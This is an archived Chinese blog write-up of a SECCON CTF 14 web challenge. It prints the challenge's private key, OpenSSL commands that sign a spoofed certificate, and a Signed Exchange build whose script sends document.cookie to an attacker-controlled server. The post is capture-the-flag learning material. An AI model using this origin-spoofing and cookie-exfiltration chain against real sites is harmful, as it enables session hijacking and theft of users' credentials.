---
title: SECCON CTF 14 Quals
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/seccon-ctf-14-quals
published_at: '2025-12-15'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
summary: 期末周，还是做了一题就润了 broken-challenge cookie 在 hack.the.planet.seccon 这个域 /hint 路由给了证书私钥 -----BEGIN EC PRIVATE KEY-----
  MHcCAQEEIDXSM3v5wDSRra/TS/InNmXoVWqm4
license: 版权归原作者所有
content_hash: sha256:c7fee26d3a954945e970727938ce0070b0566e3e7b5f2bafcb544d4147d25231
---

> **原文标题**：SECCON CTF 14 Quals
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/seccon-ctf-14-quals>
> **发布日期**：2025-12-15 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2025-12-15*

更新于
*2025-12-
14*

作者
*ENOCH*

*7~9 分钟*
阅读

> 期末周，还是做了一题就润了

## **broken-challenge**

cookie 在 `hack.the.planet.seccon` 这个域

`/hint` 路由给了证书私钥

```auto
-----BEGIN EC PRIVATE KEY-----
MHcCAQEEIDXSM3v5wDSRra/TS/InNmXoVWqm4W/HsWyJ5qzqk0lUoAoGCCqGSM49
AwEHoUQDQgAElm1pmadguVhutPv6LdLuQke8b3iTpaGBIdmc5ta9/WLs1GtFV2K5
wGUkCtk/c9u1e64FKrqqHva6JMAJFafgOw==
-----END EC PRIVATE KEY-----
```

使用SXG，让 bot 访问我们控制的 URL，但浏览器却判定当前页面的 Origin 是 `https://hack.the.planet.seccon`

先将题目给的key和crt保存为ca.key和ca.crt，然后执行

```bash
#!/bin/bash

# 准备 OpenSSL 扩展配置文件
cat <<EOF > sxg_ext.cnf
basicConstraints = CA:FALSE
keyUsage = digitalSignature
subjectAltName = DNS:hack.the.planet.seccon
1.3.6.1.4.1.11129.2.1.22 = ASN1:NULL
EOF

# 生成 CSR
openssl req -new -newkey ec:<(openssl ecparam -name prime256v1) -nodes \\
    -keyout leaf.key -out leaf.csr \\
    -subj "/CN=hack.the.planet.seccon/O=Seccon/C=JP"

# 使用题目提供的 CA 签发证书
openssl x509 -req -days 90 -in leaf.csr \\
    -CA ca.crt -CAkey ca.key -CAcreateserial \\
    -out leaf.crt -extfile sxg_ext.cnf

# 生成 OCSP 响应
openssl ocsp -index <(printf "V\\t350101000000Z\\t\\t%s\\tunknown\\t/CN=hack.the.planet.seccon\\n" "$(openssl x509 -in leaf.crt -serial -noout | cut -d= -f2)") \\
    -port 8888 -rsigner ca.crt -rkey ca.key -CA ca.crt -text &
OCSP_PID=$!
sleep 1

# 获取 OCSP 响应 DER
openssl ocsp -issuer ca.crt -cert leaf.crt \\
    -url <http://localhost:8888> -respout ocsp.der -noverify

kill $OCSP_PID
```

使用 Google 官方的 `webpackage` 工具集生成sxg

```bash
go install github.com/WICG/webpackage/go/signedexchange/cmd/...@latest
gen-certurl -pem leaf.crt -ocsp ocsp.der > cert.cbor

echo '<script>location.href="https://<vps_domain>/?flag="+document.cookie</script>' > index.html

gen-signedexchange \\
  -uri <https://hack.the.planet.seccon/> \\
  -content index.html \\
  -certificate leaf.crt \\
  -privateKey leaf.key \\
  -certUrl https://<vps_domain>/cert.cbor \\
  -validityUrl <https://hack.the.planet.seccon/resource.validity.1511128384> \\
  -expire 168h \\
  -o exploit.sxg
```

将sxg和cbor托管到服务器，注意处理Content-Type即可

```
sxg：application/signed-exchange;v=b3
cbor：application/cert-chain+cbor
```

SECCON{congratz_you_hacked_the_planet_521ce0597cdcd1e3}

[wp](/categories/wp)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[6月 7, 2026

#### 京麒CTF2026 Web 出题小记

这次出了ColorNote和NoteBoard两道题 依旧被非预期，，， ColorNote本意是打悬空标记注入，使用utf-16编码绕过谷歌浏览器限制 但被CSSLeak给非预期了，在12s的bot窗口内按位泄露token，，， 下次应该把token改长一点（ 以下是出题时写的WP： ColorN](/archives/jqctf-2026)

[5月 11, 2026

#### ACTF 2026 web 部分

CTF越来越没意思了，已经几乎纯AI了 AI越强就越要防AI，于是题目愈发变难，人类也无能为力，最后还是交给AI 至于人类何去何从？希腊奶 12307 看 Dockerfile： COPY --chmod=0600 --chown=root:root flag /flag
...
chown roo](/archives/actf-2026-web)

[3月 15, 2026

#### DesCTF 2026 WP

一个小队去打，最终是拿了三等奖（总榜第五） Misc infrared_code 题目给了一段智能电视遥控器的红外指令数据，以及一张电视输入界面的截图 先看红外数据，可以发现里面大量重复出现几类命令码。结合附件里的电视型号资料，可以把几个关键按键对上： 16 对应 Up](/archives/desctf-2026-wp)

[下一篇

N1CTF Junior 2026 1/2 出题小记](/archives/n1ctf-junior-2026-1-2)
[上一篇

CyKor CTF 2025 dbchat wp](/archives/cykor-ctf-2025)
